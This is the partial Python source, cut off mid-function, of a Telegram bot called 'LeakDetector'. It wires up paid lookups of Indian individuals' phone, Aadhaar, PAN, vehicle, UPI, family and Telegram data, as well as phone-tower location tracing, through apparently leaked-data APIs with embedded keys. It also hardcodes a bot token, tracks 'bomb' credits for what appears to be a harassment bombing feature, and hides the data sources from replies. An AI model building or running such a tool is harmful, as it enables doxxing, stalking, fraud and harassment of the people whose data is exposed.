import io, re, html, shutil, tempfile, zipfile, threading, json, os, time, logging, aiohttp, asyncio, random, string
from urllib.parse import quote
from datetime import datetime, timedelta, timezone
try:
    from zoneinfo import ZoneInfo
    IST = ZoneInfo("Asia/Kolkata")
except Exception:
    IST = timezone(timedelta(hours=5, minutes=30))
from bs4 import BeautifulSoup
from flask import Flask
from telegram import Update, ReplyKeyboardMarkup, InlineKeyboardButton, InlineKeyboardMarkup, BotCommand
from telegram.ext import Application, CommandHandler, CallbackQueryHandler, MessageHandler, ChatMemberHandler, filters, ContextTypes

logging.basicConfig(level=logging.INFO, format="%(asctime)s | %(levelname)s | %(name)s | %(message)s")
logger = logging.getLogger("LeakDetector")

# ==================== CONFIG ====================
BOT_TOKEN = os.getenv("TELEBOT_TOKEN", "8790444916:AAGY-hShJbwabbzo1GQhL66iEKP8HYXQ6Dk")
DEVELOPER_NAME = "@Skyler7565"
RAW_ADMIN = os.getenv("ADMIN_IDS", "1134471909")
ADMIN_IDS = [int(x.strip()) for x in RAW_ADMIN.split(",") if x.strip().isdigit()]
RESTRICTED_IDS = []

DEFAULT_APIS = {
    "phone": "https://api.darknetwork.site/index.php?api=api_589a37&key=key_dee960cd573af10b5fd45f3025590874&q=",
    "hi_tek": "https://api.darknetwork.site/index.php?api=api_589a37&key=key_dee960cd573af10b5fd45f3025590874&q=",
    "pan": "https://altaf-api-maker.base44.app/functions/lookup?tool=pan2info&key=Pandky&q=",
    "vehicle": "https://api.darknetwork.site/index.php?api=api_083340&key=key_f55862377f203ac29ecfd3a528f0b671&q=",
    "vehicle2": "https://api.darknetwork.site/index.php?api=api_22de77&key=key_dc18177785954410ee23f5b677e31181&q=",
    "upi": "https://api.darknetwork.site/index.php?api=api_009cb0&key=key_e610af2e4f885d148740c542de1b00b9&q=",
    "pak": "https://abhigyan-comeback-pak-number-info-a.vercel.app/info?num=",
    "ip": "http://ip-api.com/json/",
    "family": "https://api.darknetwork.site/index.php?api=unknownfamilyinfo&key=family.php&aadhar=",
    "tg": "https://dark-info.site/tg/api.php?key=Tg-to+number&num=",
    "aadhar": "https://anurixx-gift-number.vercel.app/api?num=",
    "aadhar_to_pan": "http://87.76.199.195:5020/aadhaar-to-pan?key=50-demo-hit&aadhaar=",
    "instagram": "https://altaf-api-maker.base44.app/functions/lookup?tool=instainfo&key=Instasky&q=",
    "gst": "https://gstlookup.hideme.eu.org/?gstNumber={}",
    "pan_to_gst": "https://pantogstlookupapi.onrender.com/api/search?keyword=",
    "ifsc": "https://altaf-api-maker.base44.app/functions/lookup?tool=ifsc&key=Skynow&q=",
    "pincode": "https://altaf-api-maker.base44.app/functions/lookup?tool=pincode&key=Skynow&q=",
    "tower": "https://viraj-number-to-tower-location.vercel.app/api/trace?number={}&key=virajapis2026",
    "rc_pdf": "https://rc-pdf-rax.vercel.app/rcimg?vehicle=",
}

DEFAULT_PREFIX_MODES = {
    "phone": "without_91", "hi_tek": "without_91", "vehicle2": "with_91",
    "upi": "without_91", "tower": "with_91",
    "pak": "as_is", "aadhar": "as_is", "aadhar_to_pan": "as_is", "tg": "as_is", "family": "as_is",
}

DEFAULT_FORCE_JOINS = [
    {
        "chat_id": "@skylerdarkhub",
        "link": "https://t.me/skylerdarkhub",
        "name": "Skyler Dark Hub",
    }
]

BASE_DIR = os.path.dirname(os.path.abspath(__file__))
DATA_DIR = os.getenv("DATA_DIR", BASE_DIR)
os.makedirs(DATA_DIR, exist_ok=True)
def _data_path(name): return os.path.join(DATA_DIR, name)

DATA_FILE=_data_path("user_data.json"); BLOCK_FILE=_data_path("blocked_users.json"); PENDING_FILE=_data_path("pending_users.json")
APPROVED_FILE=_data_path("approved_users.json"); QUERY_LOG_FILE=_data_path("query_log.json"); CUSTOM_BUTTONS_FILE=_data_path("custom_buttons.json")
FORCE_JOIN_FILE=_data_path("force_join.json"); DM_PERMISSION_FILE=_data_path("dm_permission.json"); DM_MODE_FILE=_data_path("dm_mode.json")
ALL_USERS_FILE=_data_path("all_users.json"); EXTRA_ADMIN_FILE=_data_path("extra_admins.json"); HIDDEN_FIELDS_FILE=_data_path("hidden_fields.json")
PER_BUTTON_FILE=_data_path("per_button_settings.json"); STATS_FILE=_data_path("button_stats.json"); BAN_REASON_FILE=_data_path("ban_reasons.json")
USER_NOTES_FILE=_data_path("user_notes.json"); MAINTENANCE_FILE=_data_path("maintenance.json"); WELCOME_FILE=_data_path("welcome.json")
FLOOD_FILE=_data_path("flood_control.json"); API_OVERRIDES_FILE=_data_path("api_overrides.json"); API_BACKUP_FILE=_data_path("api_backup.json")
ADMIN_PERMS_FILE=_data_path("admin_permissions.json"); GROUP_TRACK_FILE=_data_path("group_tracking.json"); GLOBAL_MODE_FILE=_data_path("global_mode.json")
BOMB_APIS_FILE=_data_path("bomb_apis.json"); HIDDEN_BUTTONS_FILE=_data_path("hidden_buttons.json"); LINK_BUTTONS_FILE=_data_path("link_buttons.json")
PAYMENT_FILE=_data_path("payment_methods.json"); APPROVALS_FILE=_data_path("approvals.json"); PAYMENT_VERIFY_FILE=_data_path("payment_verify.json")
PREMIUM_PENDING_FILE=_data_path("premium_pending.json"); CONFIG_FILE=_data_path("bot_config.json"); PREFIX_MODES_FILE=_data_path("prefix_modes.json")
REFERRAL_FILE=_data_path("referrals.json"); REDEEM_FILE=_data_path("redeem_codes.json"); SESSIONS_FILE=_data_path("user_sessions.json")

RC_CACHE = {}; RC_CACHE_LOCK = threading.Lock(); RC_CACHE_MAX_AGE = 3600
def cleanup_rc_cache():
    now = time.time()
    with RC_CACHE_LOCK:
        for k in [k for k, v in RC_CACHE.items() if now - v.get("created", 0) > RC_CACHE_MAX_AGE]: RC_CACHE.pop(k, None)
try:
    from PIL import Image as PILImage; HAS_PIL = True
except ImportError: HAS_PIL = False

_MENU_CACHE = {}; _MENU_CACHE_TIME = 0; _MENU_CACHE_TTL = 5
def invalidate_menu_cache():
    global _MENU_CACHE_TIME; _MENU_CACHE_TIME = 0
def get_cached_menu():
    global _MENU_CACHE, _MENU_CACHE_TIME
    now = time.time()
    if now - _MENU_CACHE_TIME > _MENU_CACHE_TTL or not _MENU_CACHE:
        _MENU_CACHE = get_bot_management_menu(); _MENU_CACHE_TIME = now
    return _MENU_CACHE

# ==================== FILE CACHE (THREAD-SAFE & AUTO-BACKUP) ====================
_file_cache = {}; _cache_lock = threading.RLock()
_CRITICAL_FILES = {
    DATA_FILE, ALL_USERS_FILE, APPROVALS_FILE, APPROVED_FILE, PENDING_FILE,
    PREMIUM_PENDING_FILE, REFERRAL_FILE, REDEEM_FILE, CONFIG_FILE, BLOCK_FILE,
    EXTRA_ADMIN_FILE, ADMIN_PERMS_FILE, QUERY_LOG_FILE,
}

def _read_json_file(fp):
    with open(fp, "r", encoding="utf-8") as f:
        return json.load(f)

def load_json(fp, default):
    with _cache_lock:
        if fp in _file_cache:
            return _file_cache[fp]
        bak = fp + ".bak"
        if os.path.exists(fp):
            try:
                data = _read_json_file(fp)
                _file_cache[fp] = data
                return data
            except Exception as e:
                logger.error(f"load_json corrupt {fp}: {e}")
                try:
                    corrupt_fp = f"{fp}.corrupt.{int(time.time())}"
                    shutil.copy2(fp, corrupt_fp)
                    logger.warning(f"Backed up corrupt file to {corrupt_fp}")
                except Exception:
                    pass
                if os.path.exists(bak):
                    try:
                        data = _read_json_file(bak)
                        _file_cache[fp] = data
                        logger.warning(f"Recovered {fp} from backup {bak}")
                        save_json(fp, data, update_backup=False)
                        return data
                    except Exception as be:
                        logger.error(f"Backup recovery failed for {fp}: {be}")
                return default
        if os.path.exists(bak):
            try:
                data = _read_json_file(bak)
                _file_cache[fp] = data
                logger.warning(f"Restored missing {fp} from backup {bak}")
                save_json(fp, data, update_backup=False)
                return data
            except Exception as be:
                logger.error(f"Backup restore failed for {fp}: {be}")
        return default

def save_json(fp, data, update_backup=True):
    with _cache_lock:
        _file_cache[fp] = data
        parent = os.path.dirname(os.path.abspath(fp))
        os.makedirs(parent, exist_ok=True)
        tmp_path = None
        try:
            payload = json.dumps(data, indent=2, ensure_ascii=False)
            if update_backup and fp in _CRITICAL_FILES and os.path.exists(fp):
                bak = fp + ".bak"
                try:
                    # Only refresh .bak when existing file is valid JSON
                    if os.path.getsize(fp) > 2:
                        _read_json_file(fp)
                        shutil.copy2(fp, bak)
                except Exception:
                    pass
            fd, tmp_path = tempfile.mkstemp(dir=parent, prefix=".tmp_", suffix=".json")
            with os.fdopen(fd, "w", encoding="utf-8") as f:
                f.write(payload)
                f.flush()
                os.fsync(f.fileno())
            os.replace(tmp_path, fp)
            tmp_path = None
        except Exception as e:
            logger.error(f"save_json {fp}: {e}")
            if tmp_path and os.path.exists(tmp_path):
                try: os.remove(tmp_path)
                except Exception: pass

def sync_all_users():
    """Ensure every user known in user_data / approvals / approved / pending / logs exists in all_users.json."""
    with _cache_lock:
        users = load_all_users()
        changed = False
        now_iso = now_ist().isoformat()

        def _ensure(uid_str, name=None, username=None, first_seen=None):
            nonlocal changed
            if not uid_str or not str(uid_str).isdigit():
                return
            k = str(uid_str)
            if k not in users or not isinstance(users[k], dict):
                users[k] = {
                    "name": name or "Unknown",
                    "last_name": "",
                    "username": username or "N/A",
                    "full_name": name or "Unknown",
                    "chat_id": int(k),
                    "first_seen": first_seen or now_iso,
                    "last_seen": first_seen or now_iso,
                }
                changed = True
            else:
                if (not users[k].get("full_name") or users[k].get("full_name") == "Unknown") and name and name != "Unknown":
                    users[k]["full_name"] = name
                    users[k]["name"] = name
                    changed = True
                if (not users[k].get("username") or users[k].get("username") == "N/A") and username and username not in ("N/A", "NoUsername"):
                    users[k]["username"] = username
                    changed = True

        for uid_str, info in list(load_data().items()):
            if isinstance(info, dict):
                _ensure(uid_str, info.get("name"), info.get("username"), info.get("signup_at"))
        for uid_str, info in list(load_approvals().items()):
            if isinstance(info, dict):
                _ensure(uid_str, None, None, info.get("approved_at"))
        for uid in list(load_approved()):
            _ensure(str(uid))
        for uid in list(load_pending()):
            _ensure(str(uid))
        for uid_str, info in list(load_premium_pending().items()):
            if isinstance(info, dict):
                _ensure(uid_str, info.get("full_name"), info.get("username"), info.get("requested_at"))
        if changed:
            save_all_users(users)
        return users

def load_data(): return load_json(DATA_FILE, {})
def save_data(d): save_json(DATA_FILE, d)
def load_blocked(): return set(load_json(BLOCK_FILE, []))
def save_blocked(d): save_json(BLOCK_FILE, list(d))
def load_pending(): return set(load_json(PENDING_FILE, []))
def save_pending(d): save_json(PENDING_FILE, list(d))
def load_approved(): return set(load_json(APPROVED_FILE, []))
def save_approved(d): save_json(APPROVED_FILE, list(d))
def load_query_log(): return load_json(QUERY_LOG_FILE, [])
def save_query_log(d): save_json(QUERY_LOG_FILE, d)
def load_custom_buttons(): return load_json(CUSTOM_BUTTONS_FILE, {})
def save_custom_buttons(d): save_json(CUSTOM_BUTTONS_FILE, d)
def _is_admin_user_id_mistake(raw_cid):
    s = str(raw_cid).strip()
    bad_ids = set()
    for aid in ADMIN_IDS:
        bad_ids.add(str(aid))
        bad_ids.add(f"-100{aid}")
        bad_ids.add(f"-{aid}")
    return s in bad_ids

def _sanitize_force_joins(entries):
    if not isinstance(entries, list):
        return [dict(x) for x in DEFAULT_FORCE_JOINS], True
    cleaned = []
    changed = False
    for ch in entries:
        if not isinstance(ch, dict):
            changed = True
            continue
        item = dict(ch)
        cid = item.get("chat_id", "")
        link = str(item.get("link", "")).strip()
        if _is_admin_user_id_mistake(cid):
            slug_m = re.match(r'^https?://(?:t|telegram)\.me/([^/?#]+)', link, re.IGNORECASE)
            if slug_m and not slug_m.group(1).startswith("+"):
                item["chat_id"] = "@" + slug_m.group(1).strip()
                changed = True
            else:
                changed = True
                continue
        if not item.get("link") and isinstance(item.get("chat_id"), str) and item["chat_id"].startswith("@"):
            item["link"] = f"https://t.me/{item['chat_id'][1:]}"
            changed = True
        if not item.get("name"):
            item["name"] = str(item.get("chat_id", "Channel")).lstrip("@") or "Channel"
            changed = True
        cleaned.append(item)
    return cleaned, changed

def load_force_joins():
    data = load_json(FORCE_JOIN_FILE, None)
    if data is None:
        defaults = [dict(x) for x in DEFAULT_FORCE_JOINS]
        save_json(FORCE_JOIN_FILE, defaults)
        return defaults
    cleaned, changed = _sanitize_force_joins(data)
    if changed:
        save_json(FORCE_JOIN_FILE, cleaned)
    return cleaned

def save_force_joins(d): save_json(FORCE_JOIN_FILE, d)
def load_dm_perm(): return set(load_json(DM_PERMISSION_FILE, []))
def save_dm_perm(d): save_json(DM_PERMISSION_FILE, list(d))
def load_dm_mode(): return load_json(DM_MODE_FILE, {"enabled": True})
def save_dm_mode(d): save_json(DM_MODE_FILE, d)
def load_all_users(): return load_json(ALL_USERS_FILE, {})
def save_all_users(d): save_json(ALL_USERS_FILE, d)
def load_extra_admins(): return set(load_json(EXTRA_ADMIN_FILE, []))
def save_extra_admins(d): save_json(EXTRA_ADMIN_FILE, list(d))
def load_stats(): return load_json(STATS_FILE, {})
def save_stats(d): save_json(STATS_FILE, d)
def load_ban_reason(): return load_json(BAN_REASON_FILE, {})
def save_ban_reason(d): save_json(BAN_REASON_FILE, d)
def load_user_notes(): return load_json(USER_NOTES_FILE, {})
def save_user_notes(d): save_json(USER_NOTES_FILE, d)
def load_maintenance(): return load_json(MAINTENANCE_FILE, {"enabled": False, "message": "🛠️ Bot is under maintenance."})
def save_maintenance(d): save_json(MAINTENANCE_FILE, d)
def load_welcome(): return load_json(WELCOME_FILE, {"message": "", "enabled": False})
def save_welcome(d): save_json(WELCOME_FILE, d)
def load_flood(): return load_json(FLOOD_FILE, {})
def save_flood(d): save_json(FLOOD_FILE, d)
def load_api_overrides(): return load_json(API_OVERRIDES_FILE, {})
def save_api_overrides(d): save_json(API_OVERRIDES_FILE, d)
def load_api_backup(): return load_json(API_BACKUP_FILE, {})
def save_api_backup(d): save_json(API_BACKUP_FILE, d)
def load_admin_perms(): return load_json(ADMIN_PERMS_FILE, {})
def save_admin_perms(d): save_json(ADMIN_PERMS_FILE, d)
def load_group_track(): return load_json(GROUP_TRACK_FILE, {})
def save_group_track(d): save_json(GROUP_TRACK_FILE, d)
def load_global_mode(): return load_json(GLOBAL_MODE_FILE, {"everyone_approved": False})
def save_global_mode(d): save_json(GLOBAL_MODE_FILE, d)
def load_custom_bomb_apis(): return load_json(BOMB_APIS_FILE, [])
def save_custom_bomb_apis(d): save_json(BOMB_APIS_FILE, d)
def load_hidden_buttons(): return set(load_json(HIDDEN_BUTTONS_FILE, []))
def save_hidden_buttons(d): save_json(HIDDEN_BUTTONS_FILE, list(d))
def load_link_buttons(): return load_json(LINK_BUTTONS_FILE, {})
def save_link_buttons(d): save_json(LINK_BUTTONS_FILE, d)
def load_payment():
    return load_json(PAYMENT_FILE, {"enabled": False, "text": "💰 Complete payment below and send screenshot to owner:", "methods": [], "qr_image_file_id": None, "premium_plans": [], "global_credit_grant": 0, "global_credit_set_at": None})
def save_payment(d): save_json(PAYMENT_FILE, d)
def load_approvals(): return load_json(APPROVALS_FILE, {})
def save_approvals(d): save_json(APPROVALS_FILE, d)
def load_payment_verify():
    return load_json(PAYMENT_VERIFY_FILE, {"auto_verify_enabled": True, "default_duration_days": 30, "notify_admin_on_payment": True, "auto_verify_mode": "manual"})
def save_payment_verify(d): save_json(PAYMENT_VERIFY_FILE, d)
def load_premium_pending(): return load_json(PREMIUM_PENDING_FILE, {})
def save_premium_pending(d): save_json(PREMIUM_PENDING_FILE, d)
def load_referrals(): return load_json(REFERRAL_FILE, {})
def save_referrals(d): save_json(REFERRAL_FILE, d)
def load_sessions(): return load_json(SESSIONS_FILE, {})
def save_sessions(d): save_json(SESSIONS_FILE, d)

def set_active_lookup(context, uid, lookup_type):
    context.user_data["__uid"] = int(uid)
    context.user_data["lookup_type"] = lookup_type
    s = load_sessions()
    s[str(uid)] = {"lookup_type": lookup_type, "updated_at": time.time()}
    save_sessions(s)

def get_active_lookup(context, uid):
    context.user_data["__uid"] = int(uid)
    lt = context.user_data.get("lookup_type")
    if lt:
        return lt
    s = load_sessions().get(str(uid))
    if isinstance(s, dict) and s.get("lookup_type"):
        if time.time() - float(s.get("updated_at", 0)) < 7200:
            context.user_data["lookup_type"] = s["lookup_type"]
            return s["lookup_type"]
    return None

def clear_active_lookup(context, uid=None):
    context.user_data.pop("lookup_type", None)
    target_uid = uid if uid is not None else context.user_data.get("__uid")
    if target_uid is not None:
        s = load_sessions()
        if str(target_uid) in s:
            s.pop(str(target_uid), None)
            save_sessions(s)
def load_redeem_codes(): return load_json(REDEEM_FILE, {})
def save_redeem_codes(d): save_json(REDEEM_FILE, d)

def load_config():
    cfg = load_json(CONFIG_FILE, {})
    defaults = {
        "owner_username": "Skyler7565",
        "owner_display": "@Skyler7565",
        "default_credits": 5,
        "referral_credits": 3,
        "powered_by": "✨ *Powered by @{owner}*",
        "powered_by_enabled": True,
    }
    for k, v in defaults.items():
        if k not in cfg: cfg[k] = v
    return cfg
def save_config(d): save_json(CONFIG_FILE, d)
def load_prefix_modes():
    d = load_json(PREFIX_MODES_FILE, None)
    if d is None: save_json(PREFIX_MODES_FILE, DEFAULT_PREFIX_MODES); return dict(DEFAULT_PREFIX_MODES)
    merged = dict(DEFAULT_PREFIX_MODES); merged.update(d); return merged
def save_prefix_modes(d): save_json(PREFIX_MODES_FILE, d)

def get_owner_username(): return load_config().get("owner_username", "Skyler7565")
def get_owner_display(): return load_config().get("owner_display", "@Skyler7565")
def get_default_credits(): return int(load_config().get("default_credits", 5))
def get_referral_credits(): return int(load_config().get("referral_credits", 3))

def powered_by_text(prefix="\n\n"):
    cfg = load_config()
    if not cfg.get("powered_by_enabled", True):
        return ""
    txt = cfg.get("powered_by", "✨ *Powered by @{owner}*")
    txt = txt.replace("{owner}", get_owner_username().lstrip("@")).replace("{display}", get_owner_display())
    if not txt.strip(): return ""
    return prefix + txt

def powered_by_html(prefix="\n"):
    cfg = load_config()
    if not cfg.get("powered_by_enabled", True):
        return ""
    txt = cfg.get("powered_by", "✨ *Powered by @{owner}*")
    txt = txt.replace("{owner}", get_owner_username().lstrip("@")).replace("{display}", get_owner_display())
    if not txt.strip(): return ""
    safe = html.escape(txt)
    safe = re.sub(r'\*([^*]+)\*', r'<i>\1</i>', safe)
    return prefix + safe

def generate_redeem_code(length=10):
    while True:
        code = "".join(random.choices(string.ascii_uppercase + string.digits, k=length))
        existing = load_redeem_codes()
        if code not in existing:
            return code

def add_premium_pending(uid, username=None, full_name=None):
    pp = load_premium_pending(); uid_str = str(uid)
    if uid_str in pp:
        pp[uid_str]["username"] = username or pp[uid_str].get("username", "N/A")
        pp[uid_str]["full_name"] = full_name or pp[uid_str].get("full_name", "Unknown")
    else:
        pp[uid_str] = {"user_id": uid, "username": username or "N/A", "full_name": full_name or "Unknown", "requested_at": now_ist().isoformat(), "status": "pending"}
    save_premium_pending(pp)

def remove_premium_pending(uid):
    pp = load_premium_pending()
    if str(uid) in pp: pp.pop(str(uid)); save_premium_pending(pp)

# ==================== GLOBAL CREDIT ====================
def set_global_credit_grant(amount):
    pay = load_payment(); pay["global_credit_grant"] = amount; pay["global_credit_set_at"] = now_ist().isoformat(); save_payment(pay)
def get_global_credit_grant(): return load_payment().get("global_credit_grant", 0)
def apply_global_credit_to_new_user(user_id):
    uid = str(user_id); data = load_data(); grant = get_global_credit_grant()
    if grant <= 0: return 0
    if data.get(uid, {}).get("global_credit_applied"): return 0
    if uid not in data:
        default_credits = get_default_credits()
        data[uid] = {"name": "Unknown", "bomb_credits": default_credits, "username": None, "signup_credits_given": True, "signup_at": now_ist().isoformat()}
    elif not data[uid].get("signup_credits_given"):
        data[uid]["bomb_credits"] = data[uid].get("bomb_credits", 0) + get_default_credits()
        data[uid]["signup_credits_given"] = True
        data[uid].setdefault("signup_at", now_ist().isoformat())
    data[uid]["bomb_credits"] = data[uid].get("bomb_credits", 0) + grant
    data[uid]["global_credit_applied"] = True
    save_data(data); return grant

PERMISSION_LEVELS = {"full": "👑 Full Access", "manager": "🔧 Manager", "readonly": "👁️ Read-Only", "credits": "🎫 Credits Only"}

def now_ist(): return datetime.now(IST)
def to_ist_str(iso_str):
    try:
        dt = datetime.fromisoformat(iso_str)
        if dt.tzinfo is None: dt = dt.replace(tzinfo=ZoneInfo("UTC"))
        return dt.astimezone(IST).strftime("%d-%m-%Y %I:%M:%S %p IST")
    except: return str(iso_str)

# ==================== APPROVAL ====================
def set_approval(user_id, days=30):
    a = load_approvals(); uid = str(user_id)
    if days <= 0: a[uid] = {"approved": True, "expires": None, "duration_days": 0, "approved_at": now_ist().isoformat()}
    else: a[uid] = {"approved": True, "expires": (now_ist() + timedelta(days=days)).isoformat(), "duration_days": days, "approved_at": now_ist().isoformat()}
    save_approvals(a)
    ap = load_approved(); ap.add(int(user_id)); save_approved(ap)
    p = load_pending(); p.discard(int(user_id)); save_pending(p)
    remove_premium_pending(user_id)

def _parse_iso_ist(iso_str):
    dt = datetime.fromisoformat(iso_str)
    if dt.tzinfo is None:
        dt = dt.replace(tzinfo=IST)
    return dt.astimezone(IST)

def is_user_approved(user_id):
    uid = str(user_id); a = load_approvals()
    if uid in a:
        info = a[uid]
        if not info.get("approved"): return False
        exp = info.get("expires")
        if exp:
            try:
                if now_ist() >= _parse_iso_ist(exp):
                    info["approved"] = False; save_approvals(a)
                    ap = load_approved(); ap.discard(int(user_id)); save_approved(ap)
                    return False
            except Exception as e:
                logger.warning(f"is_user_approved date parse {uid}: {e}")
        return True
    return int(user_id) in load_approved()

def remove_approval(user_id):
    a = load_approvals(); a.pop(str(user_id), None); save_approvals(a)
    ap = load_approved(); ap.discard(int(user_id)); save_approved(ap)

def cleanup_expired_approvals():
    a = load_approvals(); ap = load_approved(); removed = 0
    for uid, info in list(a.items()):
        if not info.get("approved"):
            continue
        exp = info.get("expires")
        if exp:
            try:
                if now_ist() >= _parse_iso_ist(exp):
                    info["approved"] = False
                    ap.discard(int(uid))
                    removed += 1
            except Exception as e:
                logger.warning(f"cleanup_expired_approvals date parse {uid}: {e}")
    if removed:
        save_approvals(a); save_approved(ap)
    return removed

def add_credits_all(amount):
    users = load_all_users(); data = load_data(); count = 0
    for uid_str in users.keys():
        if uid_str not in data: data[uid_str] = {"name": "Unknown", "bomb_credits": 0, "username": None}
        data[uid_str]["bomb_credits"] = data[uid_str].get("bomb_credits", 0) + amount
        data[uid_str]["global_credit_applied"] = True; count += 1
    save_data(data); set_global_credit_grant(amount); return count

# ==================== PHONE NORMALIZER ====================
def normalize_phone(raw, mode="with_91"):
    c = re.sub(r'[^0-9]', '', str(raw).strip())
    if not c: return None
    c = c.lstrip("0") or c
    if len(c) == 12 and c.startswith("91"): c10 = c[2:]
    elif len(c) == 11 and c.startswith("91"): c10 = c[2:]
    elif len(c) == 10: c10 = c
    elif len(c) > 10: c10 = c[-10:]
    else: c10 = c
    if mode == "with_91":
        return "91" + c10 if len(c10) == 10 else c10
    elif mode == "without_91":
        return c10
    return c10

# ==================== HTTP ====================
_aio_session = None
async def get_aio_session():
    global _aio_session
    if _aio_session is None or _aio_session.closed:
        connector = aiohttp.TCPConnector(limit=300, limit_per_host=60, ttl_dns_cache=300, enable_cleanup_closed=True, force_close=False)
        _aio_session = aiohttp.ClientSession(connector=connector, timeout=aiohttp.ClientTimeout(total=15, connect=8), headers={"User-Agent": "Mozilla/5.0 (Linux; Android 10)"})
    return _aio_session
async def close_aio_session():
    global _aio_session
    if _aio_session and not _aio_session.closed: await _aio_session.close()

class FetchResponse:
    __slots__ = ("status_code", "text")
    def __init__(self, sc, t): self.status_code = sc; self.text = t
    def json(self): return json.loads(self.text)

async def async_fetch(url, headers=None, timeout=15):
    session = await get_aio_session()
    try:
        async with session.get(url, headers=headers, timeout=aiohttp.ClientTimeout(total=timeout)) as r:
            return FetchResponse(r.status, await r.text())
    except Exception as e: logger.debug(f"fetch: {e}"); return FetchResponse(0, "")

_API_META_KEYS = {
    'status','success','message','msg','error','error_code','req_left','req_total',
    'credit','credits','developer','note','notes','notice','api','apikey','cached','cache',
    'count','total','status_code','response_time_seconds','response_time',
    'response_time_ms','duration_ms','response_format','result_type','usage_tracked',
    'from_cache','cached_at','no_results','source','powered_by','owner','author',
    'code','http_code','timestamp','file','tool'
}

def _extract_error_msg(d, default="No data found."):
    if not isinstance(d, dict):
        return default
    err = d.get("error")
    if isinstance(err, dict):
        msg = err.get("message") or err.get("msg") or err.get("detail") or err.get("code")
        if msg:
            return str(msg)
    elif isinstance(err, str) and err.strip():
        return err.strip()
    for k in ("message", "msg", "detail", "reason"):
        v = d.get(k)
        if isinstance(v, str) and v.strip():
            return v.strip()
    if isinstance(d.get("raw_response"), str):
        try:
            sub = json.loads(d["raw_response"])
            if isinstance(sub, dict):
                e_list = sub.get("data", {}).get("errors", []) if isinstance(sub.get("data"), dict) else []
                if e_list and isinstance(e_list[0], dict) and e_list[0].get("message"):
                    return str(e_list[0]["message"])
        except Exception:
            pass
    return default

def _is_error_response(d):
    if not isinstance(d, dict):
        return False
    has_payload = bool(d.get("data") or d.get("result") or d.get("results") or d.get("records"))
    if has_payload:
        return False
    if d.get("success") is False:
        return True
    if d.get("status") in (False, "error", "fail", "failed"):
        return True
    if d.get("error"):
        return True
    return False

def _has_real_data(d):
    if isinstance(d, list):
        return any(_has_real_data(item) if isinstance(item, (dict, list)) else bool(str(item).strip()) for item in d if item is not None)
    if not isinstance(d, dict) or not d: return False
    if d.get("no_results") is True: return False
    if _is_error_response(d):
        return False
    meta_keys = _API_META_KEYS
    is_api_wrapper = any(wk in d for wk in ("tool", "result", "response_format", "result_type", "duration_ms"))
    for k, v in d.items():
        kl = str(k).lower().strip()
        if kl in meta_keys or 'powered by' in kl or 'api_key' in kl or 'apikey' in kl: continue
        if kl == "query":
            if is_api_wrapper: continue
            other_real = [ok for ok, ov in d.items() if str(ok).lower().strip() not in meta_keys and str(ok).lower().strip() != "query" and ov not in (None, '', [], {}, False)]
            if not other_real: continue
        if v in (None, '', [], {}, False): continue
        if isinstance(v, (int, float)) and v == 0: continue
        if kl == "raw_response" and isinstance(v, str):
            sv = v.strip()
            if len(sv) < 2: continue
            sl = sv.lower()
            if sl.startswith(("<!doctype html", "<html", "<?xml")): continue
            if sl in ("null", "none", "[]", "{}", "not found", "no data", "no data found", "error"): continue
            return True
        if isinstance(v, str):
            sv = v.strip()
            if len(sv) < 1: continue
            if sv.lower() in ("no data", "no data found", "no results found", "not found", "null", "none", "n/a"): continue
            return True
        if isinstance(v, dict):
            if _has_real_data(v): return True
            continue
        if isinstance(v, list):
            if _has_real_data(v): return True
            continue
        return True
    return False

# ==================== TRACKING ====================
def track_group(chat):
    if chat.type not in ["group", "supergroup", "channel"]: return
    groups = load_group_track(); cid = str(chat.id)
    if cid not in groups:
        groups[cid] = {"title": chat.title or "Unknown", "type": chat.type, "added_at": now_ist().isoformat(), "searches": 0, "last_active": now_ist().isoformat()}
    else: groups[cid]["title"] = chat.title or groups[cid].get("title", "Unknown"); groups[cid]["last_active"] = now_ist().isoformat()
    save_group_track(groups)

def track_group_search(chat_id):
    groups = load_group_track(); cid = str(chat_id)
    if cid in groups:
        groups[cid]["searches"] = groups[cid].get("searches", 0) + 1; groups[cid]["last_active"] = now_ist().isoformat(); save_group_track(groups)

def get_api_url(button_key):
    ov = load_api_overrides()
    if button_key in ov: return ov[button_key]
    cb = load_custom_buttons()
    if button_key.startswith("custom_"):
        bn = button_key[7:]
        if bn in cb: return cb[bn].get("api", "")
    return DEFAULT_APIS.get(button_key, "")

def set_api_override(bk_key, new_url):
    ov = load_api_overrides(); bk = load_api_backup()
    if bk_key not in ov:
        if bk_key in DEFAULT_APIS: bk[bk_key] = DEFAULT_APIS[bk_key]
        save_api_backup(bk)
    ov[bk_key] = new_url; save_api_overrides(ov)

def undo_api_override(bk_key):
    ov = load_api_overrides(); bk = load_api_backup()
    removed = False
    if bk_key in ov: ov.pop(bk_key); save_api_overrides(ov); removed = True
    if bk_key in bk: bk.pop(bk_key); save_api_backup(bk); removed = True
    return removed

def track_button_use(button_key):
    s = load_stats(); s[button_key] = s.get(button_key, 0) + 1; save_stats(s)

def check_flood(uid, query):
    if is_admin(uid): return False
    flood = load_flood(); uid_str = str(uid); now = now_ist()
    ud = flood.get(uid_str, {"queries": [], "blocked_until": None})
    if ud.get("blocked_until"):
        try:
            if now < datetime.fromisoformat(ud["blocked_until"]): return True
        except: pass
    queries = [q for q in ud.get("queries", []) if (now - datetime.fromisoformat(q["time"])).total_seconds() < 60]
    if sum(1 for q in queries if q["query"] == query) >= 3:
        ud["blocked_until"] = (now + timedelta(seconds=60)).isoformat(); ud["queries"] = queries; flood[uid_str] = ud; save_flood(flood); return True
    queries.append({"query": query, "time": now.isoformat()})
    ud["queries"] = queries; ud.pop("blocked_until", None); flood[uid_str] = ud; save_flood(flood); return False

# ==================== HIDDEN FIELDS ====================
DEFAULT_HIDDEN = [
    "req_left","req_total","expiry","cached","cache","credit","credits","note","notes","notice","support",
    "description","desc","title","website","site","status","buy apis","buy_apis","buy","developer",
    "Developer","DEVELOPER","owner","Owner","OWNER","author","Author","AUTHOR","developer name",
    "powered by","Powered By","Powered by","apikey","api_key","API Key","API_KEY","viraj","Viraj",
    "viraj_prajapati","Viraj_Prajapati","abhigyan","Abhigyan","dark-info.site","hittadmin","success_count",
    "fail_count","error_count","inputed number","Inputed Number","response_format","result_type","duration_ms","file","tool"
]

def load_hidden_fields():
    data = load_json(HIDDEN_FIELDS_FILE, None)
    if data is None:
        save_json(HIDDEN_FIELDS_FILE, DEFAULT_HIDDEN)
        return set(DEFAULT_HIDDEN)
    return set(data)
def save_hidden_fields(d): save_json(HIDDEN_FIELDS_FILE, sorted(list(d)))

def load_per_button():
    d = load_json(PER_BUTTON_FILE, None) or {}
